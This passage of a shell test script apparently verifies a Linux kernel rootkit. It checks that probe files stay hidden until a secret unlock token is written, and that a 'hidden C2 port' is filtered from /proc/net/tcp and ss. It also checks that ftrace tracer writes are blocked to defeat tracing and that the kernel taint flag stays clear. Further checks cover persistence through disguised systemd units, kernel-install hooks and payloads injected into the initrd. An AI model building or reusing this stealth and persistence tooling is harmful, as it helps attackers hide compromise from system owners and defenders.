# A plain control must be creatable AND visible before an invisible hidden-name
# probe means anything; otherwise the whole cell is not exercised.
C17_OK=0
sudo -n sh -c ": > $CTRL" 2>/dev/null
if [ -e "$CTRL" ]; then C17_OK=1; else
    bad "C17 not exercised: /tmp not writable (control probe missing)"
fi
if [ "$C17_OK" = "1" ]; then
    sudo -n sh -c ": > $PROBE" 2>/dev/null
    if [ -e "$PROBE" ]; then
        bad "probe visible while armed"
    else
        ok "probe hidden while armed"
    fi
fi
if sudo -n -E TRIGGER_SECRET="$TRIGGER_SECRET" python3 "$NCH_DIR/scripts/unlock.py" --write >/dev/null 2>&1; then
    if [ "$C17_OK" = "1" ]; then
        [ -e "$PROBE" ] && ok "artifacts visible with token" || bad "unlock did not expose artifacts"
    fi
    sudo -n rm -f "$PROBE" 2>/dev/null
    sudo -n -E TRIGGER_SECRET="$TRIGGER_SECRET" python3 "$NCH_DIR/scripts/unlock.py" --remove >/dev/null 2>&1
    # Non-vacuous relock: a fresh hidden probe created after the token is gone
    # must be hidden again (checking a deleted path would pass regardless).
    # Only meaningful when the probe was provably created in the first place.
    if [ "$C17_OK" = "1" ]; then
        sudo -n sh -c ": > $PROBE" 2>/dev/null
        [ -e "$PROBE" ] && bad "relock: fresh probe visible after token removal" \
            || ok "relock: fresh probe hidden again"
    fi
    sudo -n rm -f "$PROBE" 2>/dev/null
else
    bad "unlock token write failed"
fi
sudo -n rm -f "$CTRL" 2>/dev/null

echo "=== C13: hidden C2 port filtered from /proc/net/tcp and ss ==="
# A control listener on a visible port proves both views still work: without
# it, over-hiding (or a missing ss) would pass as "hidden".
sudo -n pkill -f 'hp-listen' 2>/dev/null; sleep 1
nohup python3 -c '
import socket, sys, time
c = socket.socket()
c.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
c.bind(("0.0.0.0", 9999)); c.listen(1)
s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
try:
    s.bind(("0.0.0.0", 8443)); s.listen(1); print("BOUND", flush=True)
except OSError as e:
    print("BLOCKED", e.errno, flush=True)
time.sleep(20)' > /tmp/hp.out 2>&1 &
HP=$!
sleep 2
hp_state=$(head -1 /tmp/hp.out 2>/dev/null)
rows=$(sudo -n cat /proc/net/tcp /proc/net/tcp6 2>/dev/null | awk 'NR>1 {print $2}' | grep -ci ':20FB' || true)
ctl=$(sudo -n cat /proc/net/tcp /proc/net/tcp6 2>/dev/null | awk 'NR>1 {print $2}' | grep -ci ':270F' || true)
if command -v ss >/dev/null 2>&1; then
    ssrows=$(timeout 10 sudo -n ss -ltn 2>/dev/null | grep -c ':8443' || true)
    ssctl=$(timeout 10 sudo -n ss -ltn 2>/dev/null | grep -c ':9999' || true)
else
    ssrows=0; ssctl=0
fi
kill $HP 2>/dev/null; wait $HP 2>/dev/null
case "$hp_state" in
    BLOCKED*13|BLOCKED*1)
        # The bind refusal proves nothing if the control listener is also
        # invisible (over-hiding would pass silently).
        if [ "$ctl" -ge 1 ] && [ "$ssctl" -ge 1 ]; then
            ok "bind on hidden port refused ($hp_state), control 9999 visible"
        else
            bad "bind refused but control invisible (proc=$ctl ss=$ssctl)"
        fi;;
    BLOCKED*98)
        bad "port 8443 already in use — test invalid";;
    BLOCKED*)
        bad "bind failed with unexpected errno ($hp_state)";;
    BOUND*)
        if [ "$ctl" -ge 1 ] && [ "$ssctl" -ge 1 ]; then
            if [ "$rows" = "0" ] && [ "$ssrows" = "0" ]; then
                ok "8443 hidden, control 9999 visible in both views"
            else
                bad "hidden port visible (proc=$rows ss=$ssrows)"
            fi
        else
            bad "control listener not visible (proc=$ctl ss=$ssctl) — views broken"
        fi;;
    *) bad "listener start failed: ${hp_state:-no output}";;
esac
rm -f /tmp/hp.out
echo "=== C14: ftrace liveness + tracefs plausibility (v8.6) ==="
# F1/SD-2: enabling a tracer flips recs — with the stale-snapshot bug this
# ftrace_kills the host. SD-1: AFF must be non-empty. F4: tracing_on
# roundtrip must read back what was written.
TDIR=/sys/kernel/tracing
[ -d "$TDIR" ] || TDIR=/sys/kernel/debug/tracing
[ -f "$TDIR/current_tracer" ] || TDIR=/sys/kernel/debug/tracing
oops_before_lines=$(sudo -n dmesg 2>/dev/null | wc -l)
if [ "$oops_before_lines" -eq 0 ]; then
    bad "dmesg unreadable before tracer test (no-op comparison)"
fi
oops_before=$(sudo -n dmesg 2>/dev/null | grep -cE "Oops: |kernel BUG at" || true)
# On <4.17: NCH_HIDE_ZERO kprobe degrades to observe-only on Ubuntu 4.4 (symbols
# absent), so tracing_set_tracer("function") runs → ftrace_disabled=1 or tracefs
# deadlock after C8 UMH exec.  Skip the write to avoid permanent damage.
_kver_maj=$(uname -r | cut -d. -f1)
_kver_min=$(uname -r | cut -d. -f2 | cut -d- -f1 | cut -d. -f1)
_do_func_tracer=0
{ [ "$_kver_maj" -gt 4 ] || ([ "$_kver_maj" -eq 4 ] && [ "$_kver_min" -ge 17 ]); } && _do_func_tracer=1
tracer_readback=""; _tr_write_ok=0
if [ "$_do_func_tracer" = "1" ]; then
    # Crediting interception from a 'nop' readback alone is vacuous: if the
    # write fails for any unrelated reason (ftrace_disabled from earlier
    # IPMODIFY damage, EIO, tracefs read-only) current_tracer keeps its default
    # 'nop' and nothing was tested. Keep tee's exit status.
    if echo "function" | sudo -n tee "$TDIR/current_tracer" >/dev/null 2>&1; then
        _tr_write_ok=1
    fi
    sleep 1
    tracer_readback=$(sudo -n cat "$TDIR/current_tracer" 2>/dev/null)
    echo "nop" | sudo -n tee "$TDIR/current_tracer" >/dev/null 2>&1
fi
oops_after=$(sudo -n dmesg 2>/dev/null | grep -cE "Oops: |kernel BUG at" || true)
if [ -z "$oops_after$oops_before" ]; then
    bad "tracer oops comparison unavailable (dmesg unreadable)"
elif [ "$oops_after" != "$oops_before" ]; then
    bad "oops delta: $oops_before->$oops_after tracer='$tracer_readback'"
elif [ "$_do_func_tracer" != "1" ]; then
    # <4.17 never attempts the write, so crediting interception would be a
    # vacuous PASS: the guard below never ran. Same treatment as the sibling
    # AFF/tracing_on cells.
    skip "kernel <4.17: current_tracer write not attempted"
elif [ "$_tr_write_ok" != "1" ]; then
    bad "current_tracer write failed (tracefs gone read-only/ftrace disabled); interception not exercised"
elif [ "$tracer_readback" != "nop" ]; then
    # The module's write filter must keep current_tracer pinned at nop
    # (anti-ftrace); a successful 'function' readback means it is bypassed.
    bad "tracer write not intercepted (current_tracer='$tracer_readback')"
else
    ok "tracer write intercepted (current_tracer='nop'), no oops"
fi

if [ "$_do_func_tracer" = "1" ]; then
    aff_lines=$(sudo -n cat "$TDIR/available_filter_functions" 2>/dev/null | wc -l)
    [ "$aff_lines" -gt 1000 ] && ok "AFF plausible ($aff_lines)" || bad "AFF empty/short: $aff_lines"
    echo 0 | sudo -n tee "$TDIR/tracing_on" >/dev/null 2>&1
    ton=$(sudo -n cat "$TDIR/tracing_on" 2>/dev/null)
    echo 1 | sudo -n tee "$TDIR/tracing_on" >/dev/null 2>&1
    [ "$ton" = "0" ] && ok "tracing_on roundtrip" || bad "tracing_on readback: '$ton'"
else
    # <4.17: tracefs deadlocks after C8 UMH exec on Ubuntu 4.4 — C16/C17 not testable.
    skip "kernel <4.17: AFF not testable"
    skip "kernel <4.17: tracing_on not testable"
fi

echo "=== C18: taint after late phases ==="
tlate=$(python3 -c "import os;fd=os.open('/proc/sys/kernel/tainted',os.O_RDONLY);print(os.pread(fd,32,0).decode().strip());os.close(fd)" 2>/dev/null)
[ "$tlate" = "0" ] && ok "untainted after C8/C13/C15/C16/C17" || bad "taint=$tlate after late phases"

if [ "${NCH_BATTERY_UNINSTALL:-0}" = "1" ]; then
    echo "=== C19: uninstall idempotency (opt-in) ==="
    # Stage the full artifact set the uninstall must remove (fresh creates
    # are allowed while armed; existing files would be write-denied).
    # Stage in the unlock window: the whole /var/lib/.cache_ prefix is
    # write-protected while armed, so armed creates would be denied and every
    # "removed" assertion below would be vacuous.
    sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
        python3 "$NCH_DIR/scripts/unlock.py" --write >/dev/null 2>&1
    sudo -n mkdir -p /var/lib/.cache_sys /etc/initramfs/post-update.d /etc/kernel/install.d
    sudo -n sh -c 'echo x > /var/lib/.cache_sys/blob.bin' 2>/dev/null
    sudo -n sh -c 'echo x > /etc/initramfs/post-update.d/zz-netcore' 2>/dev/null
    sudo -n sh -c 'echo x > /var/lib/.cache_helper' 2>/dev/null
    sudo -n sh -c 'echo x > /var/lib/.cache_sysdata' 2>/dev/null
    sudo -n sh -c 'echo x > /etc/kernel/install.d/99-nch-persist.install' 2>/dev/null
    sudo -n sh -c 'echo x > /etc/systemd/system/kmod-net-mgr.service' 2>/dev/null
    # The residue checks below are only meaningful while the module is
    # unlocked: prove the window with a known-hidden probe first.
    : > /tmp/.cache_c19_probe 2>/dev/null || true
    if [ ! -e /tmp/.cache_c19_probe ]; then
        bad "C19 unlock window not in effect (residue checks would be vacuous)"
    fi
    rm -f /tmp/.cache_c19_probe 2>/dev/null || true
    STAGED=0
    for f in /var/lib/.cache_sys/blob.bin /etc/initramfs/post-update.d/zz-netcore \
             /var/lib/.cache_helper /var/lib/.cache_sysdata \
             /etc/kernel/install.d/99-nch-persist.install \
             /etc/systemd/system/kmod-net-mgr.service; do
        [ -e "$f" ] || { STAGED=1; bad "window control: $f missing after staging"; }
    done
    [ "$STAGED" = "0" ] && ok "window control: all staged artifacts visible" \
        || bad "window control failed (residue checks would be vacuous)"
    sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
        python3 "$NCH_DIR/scripts/unlock.py" --remove >/dev/null 2>&1
    # Fail-closed negative: without TRIGGER_SECRET *and* without config.mk
    # (uninstall auto-sources the secret from it) the uninstall must refuse
    # and leave the protected artifacts in place.
    CFG_MOVED=0
    if [ -f "$NCH_DIR/config.mk" ]; then
        mv "$NCH_DIR/config.mk" "$NCH_DIR/config.mk.c19"; CFG_MOVED=1
    fi
    if sudo -n env -u TRIGGER_SECRET bash "$NCH_DIR/persist/uninstall.sh" >/tmp/un0.log 2>&1; then
        bad "uninstall without a secret did not fail"
    else
        ok "uninstall refuses without a usable secret"
    fi
    [ "$CFG_MOVED" = "1" ] && mv "$NCH_DIR/config.mk.c19" "$NCH_DIR/config.mk"
    sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
        bash "$NCH_DIR/persist/uninstall.sh" >/tmp/un1.log 2>&1; r1=$?
    sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
        bash "$NCH_DIR/persist/uninstall.sh" >/tmp/un2.log 2>&1; r2=$?
    { [ "$r1" = "0" ] && [ "$r2" = "0" ]; } && ok "uninstall rc=0 on both runs" \
        || bad "uninstall rc=$r1/$r2 (see /tmp/un1.log)"
    # The module is still loaded: a locked stat of /var/lib/.cache_* always
    # reads ENOENT. Verify inside the unlock window so the check can fail.
    sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
        python3 "$NCH_DIR/scripts/unlock.py" --write >/dev/null 2>&1
    [ -e /var/lib/.cache_hash ] && bad "baseline left behind" || ok "baseline removed"
    [ -e /etc/initramfs/post-update.d/zz-netcore ] && bad "update hook left behind" || ok "update hook removed"
    [ -d /var/lib/.cache_sys ] && bad "payload dir left behind" || ok "payload dir removed"
    [ -e /var/lib/.cache_helper ] && bad ".cache_helper left behind" || ok ".cache_helper removed"
    [ -e /var/lib/.cache_sysdata ] && bad ".cache_sysdata left behind" || ok ".cache_sysdata removed"
    [ -e /etc/kernel/install.d/99-nch-persist.install ] && bad "kernel-install hook left behind" || ok "kernel-install hook removed"
    [ -e /etc/systemd/system/kmod-net-mgr.service ] && bad "systemd unit left behind" || ok "systemd unit absent"
    sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
        python3 "$NCH_DIR/scripts/unlock.py" --remove >/dev/null 2>&1
    if python3 - "$NCH_DIR/persist" <<'PY'
import glob, subprocess, sys
sys.path.insert(0, sys.argv[1])
from initrd_inject import split_initrd, DEC
from cpio_edit import ARTIFACTS
NAMES = [n.encode() for n in ARTIFACTS]
paths = sorted(glob.glob('/boot/initrd.img-*') + glob.glob('/boot/initramfs-*.img')
                   + glob.glob('/boot/*/*/initrd'))
if not paths:
    sys.exit(1)
bad = []
for path in paths:
    data = open(path, 'rb').read()
    parts = split_initrd(data)
    if not parts:
        bad.append('%s: unparsable initrd' % path)
        continue
    _early, main, key = parts
    if key != 'cpio':
        r = subprocess.run(DEC[key], input=main, capture_output=True)
        if r.returncode != 0:
            bad.append('%s: decompress rc=%d' % (path, r.returncode))
            continue
        main = r.stdout
    blob = _early + main
    if any(n in blob for n in NAMES):
        bad.append(path)
sys.exit(1 if bad else 0)
PY
    then
        ok "initrd free of payload members"
    else
        bad "payload still present in initrd after uninstall"
    fi
    rm -f /tmp/un1.log /tmp/un2.log
fi

echo ""
echo "CHECK_COUNT $PASS $FAIL"
[ "$SKIPPED" -gt 0 ] && echo "SKIPPED_COUNT $SKIPPED"
echo "=== RESULTS: $PASS pass, $FAIL fail, $SKIPPED skipped ==="
[ $FAIL -eq 0 ] && echo "ALL_PASS ($PASS checks)" || echo "FAILED"
exit $FAIL
